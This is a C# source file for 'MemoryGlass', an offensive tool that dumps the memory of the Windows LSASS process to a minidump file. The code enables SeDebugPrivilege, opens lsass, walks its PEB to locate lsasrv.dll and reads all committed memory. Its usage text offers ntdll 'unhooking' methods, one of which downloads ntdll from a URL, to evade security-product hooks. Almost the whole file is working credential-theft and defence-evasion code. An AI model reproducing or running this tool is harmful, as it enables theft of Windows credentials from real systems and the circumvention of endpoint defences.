using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

namespace MemoryGlass
{
    /// <summary>
    /// Main program for creating memory dumps of the LSASS process.
    /// </summary>
    internal class Program
    {
        #region Constants

        private const string TARGET_PROCESS_NAME = "lsass";
        private const long MAX_PROCESS_ADDRESS = 0x7FFFFFFEFFFF;
        private const uint SE_DEBUG_PRIVILEGE_LUID = 20;
        private const uint SE_PRIVILEGE_ENABLED = 0x00000002;

        #endregion

        #region Structures

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct UNICODE_STRING
        {
            public ushort Length;
            public ushort MaximumLength;
            public IntPtr Buffer;
        }

        #endregion

        #region Main Entry Point

        static void Main(string[] args)
        {
            try
            {
                // Show usage if no arguments provided or help is requested
                if (args.Length == 0 ||
                    (args.Length > 0 && (args[0] == "-h" || args[0] == "--help" || args[0] == "/?")))
                {
                    ShowUsage();
                    return;
                }

                // Validate process architecture
                ValidateProcessArchitecture();

                // Parse command-line arguments
                var config = ParseArguments(args);

                // Replace ntdll library to bypass hooks
                ApplyNtdllUnhooking(config.UnhookingOption, config.UnhookingParameter);

                // Declare outputPath in outer scope
                string outputPath = string.Empty;

                // Enable debug privileges FIRST (before opening process)
                EnableDebugPrivileges();

                // Get process handle
                IntPtr processHandle = OpenTargetProcess();

                try
                {
                    // Get module information from LSASS process
                    List<ModuleInformation> moduleInformationList = GetModuleInformation(processHandle);

                    // Get memory region information and dump memory
                    var (memory64InfoList, memoryRegionsData) = EnumerateAndDumpMemoryRegions(processHandle);

                    // Create minidump file
                    outputPath = GenerateOutputPath(config.OutputPath);
                    MinidumpWriter.CreateMinidump(moduleInformationList, memory64InfoList, memoryRegionsData, outputPath);
                }
                finally
                {
                    NativeMethods.NtClose(processHandle);
                }

                Console.WriteLine("[+] Memory dump completed successfully.");
                Console.WriteLine($"[+] Output file: {Path.GetFullPath(outputPath)}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Fatal error: {ex.Message}");
                Console.WriteLine($"[-] Stack trace: {ex.StackTrace}");
                Environment.Exit(-1);
            }
        }

        #endregion

        #region Private Methods - Initialization

        /// <summary>
        /// Configuration parsed from command-line arguments.
        /// </summary>
        private class ProgramConfiguration
        {
            public string OutputPath { get; set; }
            public string UnhookingOption { get; set; }
            public string UnhookingParameter { get; set; }
        }

        /// <summary>
        /// Shows usage information.
        /// </summary>
        private static void ShowUsage()
        {
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("MemoryGlass - Hold the past. See it clearly.");
            Console.WriteLine("============================================");
            Console.ResetColor();
            Console.WriteLine();
            Console.WriteLine("Usage:");
            Console.WriteLine("  MemoryGlass.exe [output_path] [unhook_option] [unhook_parameter]");
            Console.WriteLine();
            Console.WriteLine("Arguments:");
            Console.WriteLine("  output_path         Path to output dump file (default: proc_<PID>.dmp in current directory)");
            Console.WriteLine("                      Examples: dump.dmp, C:\\Dumps\\lsass.dmp, \\\\server\\share\\dump.dmp");
            Console.WriteLine();
            Console.WriteLine("  unhook_option       Ntdll unhooking method (optional, default: none)");
            Console.WriteLine("                      Options: disk, knowndlls, debugproc, download");
            Console.WriteLine();
            Console.WriteLine("  unhook_parameter    Parameter for unhooking method (optional)");
            Console.WriteLine("                      - disk: Path to ntdll.dll (default: C:\\Windows\\System32\\ntdll.dll)");
            Console.WriteLine("                      - debugproc: Path to process (default: C:\\Windows\\System32\\calc.exe)");
            Console.WriteLine("                      - download: URL to ntdll.dll (default: http://127.0.0.1/ntdll.dll)");
            Console.WriteLine();
            Console.WriteLine("Examples:");
            Console.WriteLine("  MemoryGlass.exe dump.dmp");
            Console.WriteLine("  MemoryGlass.exe C:\\Dumps\\lsass_dump.dmp");
            Console.WriteLine("  MemoryGlass.exe C:\\Dumps\\lsass.dmp knowndlls");
            Console.WriteLine("  MemoryGlass.exe dump.dmp disk C:\\Windows\\System32\\ntdll.dll");
            Console.WriteLine("  MemoryGlass.exe dump.dmp debugproc C:\\Windows\\System32\\notepad.exe");
            Console.WriteLine();
            Console.WriteLine("Note: This tool requires administrative privileges.");
        }

        /// <summary>
        /// Parses command-line arguments.
        /// </summary>
        private static ProgramConfiguration ParseArguments(string[] args)
        {
            var config = new ProgramConfiguration
            {
                OutputPath = null,
                UnhookingOption = "default",
                UnhookingParameter = string.Empty
            };

            if (args.Length >= 1)
            {
                // First argument: output path (if not an unhooking option)
                string firstArg = args[0].ToLowerInvariant();
                if (firstArg == "disk" || firstArg == "knowndlls" || firstArg == "debugproc" || firstArg == "download")
                {
                    // First arg is unhooking option, no custom output path
                    config.UnhookingOption = args[0];
                }
                else
                {
                    // First arg is output path
                    config.OutputPath = args[0];
                }
            }

            if (args.Length >= 2)
            {
                // If first arg was output path, second is unhooking option
                if (config.OutputPath != null)
                {
                    config.UnhookingOption = args[1];
                }
                else
                {
                    // If first arg was unhooking option, second is its parameter
                    config.UnhookingParameter = args[1];
                }
            }

            if (args.Length >= 3)
            {
                // Third argument: unhooking parameter (when output path is specified)
                config.UnhookingParameter = args[2];
            }

            return config;
        }

        /// <summary>
        /// Validates that the process is running as 64-bit.
        /// </summary>
        private static void ValidateProcessArchitecture()
        {
            if (!Environment.Is64BitProcess)
            {
                throw new InvalidOperationException("This program must be compiled and run as a 64-bit binary.");
            }
        }

        /// <summary>
        /// Applies ntdll unhooking based on configuration.
        /// </summary>
        private static void ApplyNtdllUnhooking(string unhookingOption, string wildcardValue)
        {
            if (unhookingOption != "default")
            {
                Console.WriteLine($"[+] Applying ntdll unhooking: {unhookingOption}");
                NtdllUnhookingService.ReplaceLibrary(unhookingOption, wildcardValue);
            }
        }

        /// <summary>
        /// Generates the output path for the dump file.
        /// </summary>
        private static string GenerateOutputPath(string customPath)
        {
            // If custom path is provided, use it
            if (!string.IsNullOrWhiteSpace(customPath))
            {
                // Ensure directory exists
                string directory = Path.GetDirectoryName(customPath);
                if (!string.IsNullOrEmpty(directory) && !Directory.Exists(directory))
                {
                    Console.WriteLine($"[+] Creating directory: {directory}");
                    Directory.CreateDirectory(directory);
                }

                // Validate file extension
                string extension = Path.GetExtension(customPath);
                if (string.IsNullOrEmpty(extension))
                {
                    customPath += ".dmp";
                }

                return customPath;
            }

            // Default: current directory with PID-based name
            int pid = Process.GetProcessesByName(TARGET_PROCESS_NAME)[0].Id;
            return $"proc_{pid}.dmp";
        }

        #endregion

        #region Private Methods - Module Information

        /// <summary>
        /// Retrieves module information from the target LSASS process using NtQueryInformationProcess.
        /// </summary>
        private static List<ModuleInformation> GetModuleInformation(IntPtr processHandle)
        {
            Console.WriteLine("[+] Retrieving lsasrv.dll module information from LSASS process...");

            List<ModuleInformation> moduleList = new List<ModuleInformation>();

            try
            {
                // Get PEB address using NtQueryInformationProcess
                IntPtr pebAddress = GetProcessPebAddress(processHandle);
                Console.WriteLine($"[+] PEB address: 0x{pebAddress:X}");

                // Get lsasrv.dll module info from PEB
                ModuleInformation lsasrvModule = GetLsasrvModuleFromPeb(processHandle, pebAddress);
                if (lsasrvModule != null)
                {
                    moduleList.Add(lsasrvModule);
                    Console.WriteLine($"[+] lsasrv.dll found - Base: 0x{lsasrvModule.Address:X}, Size: {lsasrvModule.Size} bytes");
                }
                else
                {
                    Console.WriteLine("[-] lsasrv.dll not found, using fallback");
                    // Fallback: add with zero values (still creates valid minidump)
                    moduleList.Add(new ModuleInformation("lsasrv.dll", @"C:\Windows\System32\lsasrv.dll", IntPtr.Zero, 0));
                }

                Console.WriteLine($"[+] Module information retrieved successfully");
                return moduleList;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Error retrieving module information: {ex.Message}");

                // Fallback: return lsasrv.dll with zero address/size
                return new List<ModuleInformation>
                {
                    new ModuleInformation("lsasrv.dll", @"C:\Windows\System32\lsasrv.dll", IntPtr.Zero, 0)
                };
            }
        }

        /// <summary>
        /// Gets the PEB address of the target process using NtQueryInformationProcess.
        /// </summary>
        private static IntPtr GetProcessPebAddress(IntPtr processHandle)
        {
            NativeMethods.PROCESS_BASIC_INFORMATION pbi = new NativeMethods.PROCESS_BASIC_INFORMATION();
            int pbiSize = Marshal.SizeOf(typeof(NativeMethods.PROCESS_BASIC_INFORMATION));
            IntPtr pbiPtr = Marshal.AllocHGlobal(pbiSize);

            try
            {
                uint ntStatus = NativeMethods.NtQueryInformationProcess(
                    processHandle,
                    NativeMethods.ProcessBasicInformation,
                    pbiPtr,
                    (uint)pbiSize,
                    out _);

                if (ntStatus != 0)
                {
                    throw new InvalidOperationException($"NtQueryInformationProcess failed. NTSTATUS: 0x{ntStatus:X}");
                }

                pbi = Marshal.PtrToStructure<NativeMethods.PROCESS_BASIC_INFORMATION>(pbiPtr);
                return pbi.PebBaseAddress;
            }
            finally
            {
                Marshal.FreeHGlobal(pbiPtr);
            }
        }

        /// <summary>
        /// Retrieves lsasrv.dll module information from the target process PEB.
        /// </summary>
        private static ModuleInformation GetLsasrvModuleFromPeb(IntPtr processHandle, IntPtr pebAddress)
        {
            try
            {
                // Read PEB structure
                byte[] pebBuffer = new byte[Marshal.SizeOf<NativeMethods.PEB>()];
                uint ntStatus = NativeMethods.NtReadVirtualMemory(
                    processHandle,
                    pebAddress,
                    pebBuffer,
                    pebBuffer.Length,
                    out _);

                if (ntStatus != 0)
                {
                    Console.WriteLine($"[-] Failed to read PEB. NTSTATUS: 0x{ntStatus:X}");
                    return null;
                }

                // Parse PEB to get LDR pointer
                IntPtr ldrPtr = GetLdrPointerFromPeb(pebBuffer);
                if (ldrPtr == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to get LDR pointer from PEB");
                    return null;
                }

                // Read LDR_DATA structure
                byte[] ldrBuffer = new byte[Marshal.SizeOf<NativeMethods.PEB_LDR_DATA>()];
                ntStatus = NativeMethods.NtReadVirtualMemory(
                    processHandle,
                    ldrPtr,
                    ldrBuffer,
                    ldrBuffer.Length,
                    out _);

                if (ntStatus != 0)
                {
                    Console.WriteLine($"[-] Failed to read LDR_DATA. NTSTATUS: 0x{ntStatus:X}");
                    return null;
                }

                // Parse LDR_DATA and walk module list to find lsasrv.dll
                return WalkModuleListForLsasrv(processHandle, ldrBuffer);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Error parsing PEB: {ex.Message}");
                return null;
            }
        }

        /// <summary>
        /// Extracts the LDR pointer from PEB buffer.
        /// </summary>
        private static IntPtr GetLdrPointerFromPeb(byte[] pebBuffer)
        {
            // PEB.Ldr is at offset 0x18 in 64-bit processes
            const int LDR_OFFSET = 0x18;
            
            if (pebBuffer.Length < LDR_OFFSET + 8)
                return IntPtr.Zero;

            return new IntPtr(BitConverter.ToInt64(pebBuffer, LDR_OFFSET));
        }

        /// <summary>
        /// Walks the module list to find lsasrv.dll.
        /// </summary>
        private static ModuleInformation WalkModuleListForLsasrv(IntPtr processHandle, byte[] ldrBuffer)
        {
            try
            {
                // Get the first entry in InLoadOrderModuleList (offset 0x10 in LDR_DATA)
                const int IN_LOAD_ORDER_OFFSET = 0x10;
                IntPtr firstEntry = new IntPtr(BitConverter.ToInt64(ldrBuffer, IN_LOAD_ORDER_OFFSET));
                IntPtr currentEntry = firstEntry;

                // Walk the circular linked list
                do
                {
                    // Read LDR_DATA_TABLE_ENTRY
                    byte[] entryBuffer = new byte[Marshal.SizeOf<NativeMethods.LDR_DATA_TABLE_ENTRY>()];
                    uint ntStatus = NativeMethods.NtReadVirtualMemory(
                        processHandle,
                        currentEntry,
                        entryBuffer,
                        entryBuffer.Length,
                        out _);

                    if (ntStatus != 0)
                        break;

                    // Extract module information
                    IntPtr dllBase = new IntPtr(BitConverter.ToInt64(entryBuffer, 0x30)); // DllBase offset
                    uint sizeOfImage = BitConverter.ToUInt32(entryBuffer, 0x40); // SizeOfImage offset

                    // Get BaseDllName (offset 0x58)
                    ushort nameLength = BitConverter.ToUInt16(entryBuffer, 0x58);
                    IntPtr nameBuffer = new IntPtr(BitConverter.ToInt64(entryBuffer, 0x60));

                    if (nameLength > 0 && nameBuffer != IntPtr.Zero)
                    {
                        byte[] nameBytes = new byte[nameLength];
                        ntStatus = NativeMethods.NtReadVirtualMemory(
                            processHandle,
                            nameBuffer,
                            nameBytes,
                            nameBytes.Length,
                            out _);

                        if (ntStatus == 0)
                        {
                            string moduleName = Encoding.Unicode.GetString(nameBytes);
                            if (moduleName.Equals("lsasrv.dll", StringComparison.OrdinalIgnoreCase))
                            {
                                return new ModuleInformation(
                                    "lsasrv.dll",
                                    @"C:\Windows\System32\lsasrv.dll",
                                    dllBase,
                                    (int)sizeOfImage);
                            }
                        }
                    }

                    // Move to next entry (Flink is at offset 0x00)
                    currentEntry = new IntPtr(BitConverter.ToInt64(entryBuffer, 0x00));

                } while (currentEntry != firstEntry && currentEntry != IntPtr.Zero);

                return null;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Error walking module list: {ex.Message}");
                return null;
            }
        }

        #endregion

        #region Private Methods - Memory Dumping

        /// <summary>
        /// Enables SeDebugPrivilege for the current process.
        /// </summary>
        private static void EnableDebugPrivileges()
        {
            Console.WriteLine("[+] Enabling SeDebugPrivilege...");

            IntPtr currentProcess = Process.GetCurrentProcess().Handle;
            IntPtr tokenHandle = IntPtr.Zero;

            try
            {
                uint ntStatus = NativeMethods.NtOpenProcessToken(
                    currentProcess,
                    NativeMethods.TOKEN_QUERY | NativeMethods.TOKEN_ADJUST_PRIVILEGES,
                    ref tokenHandle);

                if (ntStatus != 0)
                {
                    throw new InvalidOperationException($"Failed to open process token. NTSTATUS: 0x{ntStatus:X}");
                }

                NativeMethods.TOKEN_PRIVILEGES tokenPrivileges = new NativeMethods.TOKEN_PRIVILEGES
                {
                    PrivilegeCount = 1,
                    Luid = new NativeMethods.LUID
                    {
                        LowPart = SE_DEBUG_PRIVILEGE_LUID,
                        HighPart = 0
                    },
                    Attributes = SE_PRIVILEGE_ENABLED
                };

                ntStatus = NativeMethods.NtAdjustPrivilegesToken(
                    tokenHandle,
                    false,
                    ref tokenPrivileges,
                    (uint)Marshal.SizeOf(typeof(NativeMethods.TOKEN_PRIVILEGES)),
                    IntPtr.Zero,
                    IntPtr.Zero);

                if (ntStatus != 0)
                {
                    throw new InvalidOperationException(
                        $"Failed to adjust token privileges. NTSTATUS: 0x{ntStatus:X}. " +
                        "Note: You may need to calculate the LUID using LookupPrivilegeValue.");
                }

                Console.WriteLine("[+] SeDebugPrivilege enabled successfully.");
            }
            finally
            {
                if (tokenHandle != IntPtr.Zero)
                {
                    NativeMethods.NtClose(tokenHandle);
                }
            }
        }

        /// <summary>
        /// Opens a handle to the target process.
        /// </summary>
        private static IntPtr OpenTargetProcess()
        {
            Process[] processes = Process.GetProcessesByName(TARGET_PROCESS_NAME);
            if (processes.Length == 0)
            {
                throw new InvalidOperationException($"Target process '{TARGET_PROCESS_NAME}' not found.");
            }

            int processPid = processes[0].Id;
            Console.WriteLine($"[+] Target process PID: {processPid}");

            NativeMethods.CLIENT_ID clientId = new NativeMethods.CLIENT_ID
            {
                UniqueProcess = (IntPtr)processPid,
                UniqueThread = IntPtr.Zero
            };

            NativeMethods.OBJECT_ATTRIBUTES objectAttributes = new NativeMethods.OBJECT_ATTRIBUTES();

            IntPtr processHandle = IntPtr.Zero;
            uint ntStatus = NativeMethods.NtOpenProcess(
                ref processHandle,
                NativeMethods.PROCESS_QUERY_INFORMATION | NativeMethods.PROCESS_VM_READ,
                ref objectAttributes,
                ref clientId);

            if (ntStatus != 0)
            {
                throw new InvalidOperationException(
                    $"Failed to open process. NTSTATUS: 0x{ntStatus:X}. " +
                    "If you get 0xC0000022 errors, the PEB may be unreadable.");
            }

            Console.WriteLine($"[+] Process handle obtained: 0x{processHandle:X}");
            return processHandle;
        }

        /// <summary>
        /// Enumerates and dumps all readable memory regions from the target process.
        /// </summary>
        private static (List<NativeMethods.Memory64Info>, byte[]) EnumerateAndDumpMemoryRegions(IntPtr processHandle)
        {
            List<NativeMethods.Memory64Info> memory64InfoList = new List<NativeMethods.Memory64Info>();
            List<byte> memoryData = new List<byte>();

            IntPtr currentAddress = IntPtr.Zero;
            int regionsProcessed = 0;

            while ((long)currentAddress < MAX_PROCESS_ADDRESS)
            {
                uint ntStatus = NativeMethods.NtQueryVirtualMemory(
                    processHandle,
                    currentAddress,
                    NativeMethods.MemoryBasicInformation,
                    out NativeMethods.MEMORY_BASIC_INFORMATION mbi,
                    0x30,
                    out _);

                if (ntStatus != 0)
                {
                    // Move to next region
                    currentAddress = (IntPtr)((ulong)currentAddress + 0x1000);
                    continue;
                }

                // Check if memory is readable and committed
                if (mbi.Protect != NativeMethods.PAGE_NOACCESS && mbi.State == NativeMethods.MEM_COMMIT)
                {
                    // Add memory region info
                    memory64InfoList.Add(new NativeMethods.Memory64Info
                    {
                        Address = mbi.BaseAddress,
                        Size = mbi.RegionSize
                    });

                    // Dump memory region
                    byte[] buffer = new byte[(int)mbi.RegionSize];
                    ntStatus = NativeMethods.NtReadVirtualMemory(
                        processHandle,
                        mbi.BaseAddress,
                        buffer,
                        (int)mbi.RegionSize,
                        out _);

                    // Add buffer even if partial read (status 0x8000000D = partial read)
                    if (ntStatus == 0 || ntStatus == 0x8000000D)
                    {
                        memoryData.AddRange(buffer);
                    }
                    else
                    {
                        Console.WriteLine($"[-] Warning: Failed to read memory at 0x{mbi.BaseAddress:X}. NTSTATUS: 0x{ntStatus:X}");
                    }

                    regionsProcessed++;
                    if (regionsProcessed % 1000 == 0)
                    {
                        Console.WriteLine($"[+] Processed {regionsProcessed} memory regions...");
                    }
                }

                // Move to next memory region
                currentAddress = (IntPtr)((ulong)currentAddress + (ulong)mbi.RegionSize);
            }

            Console.WriteLine($"[+] Total memory regions dumped: {memory64InfoList.Count}");
            Console.WriteLine($"[+] Total memory size: {memoryData.Count / (1024 * 1024)} MB");

            return (memory64InfoList, memoryData.ToArray());
        }

        #endregion
    }
}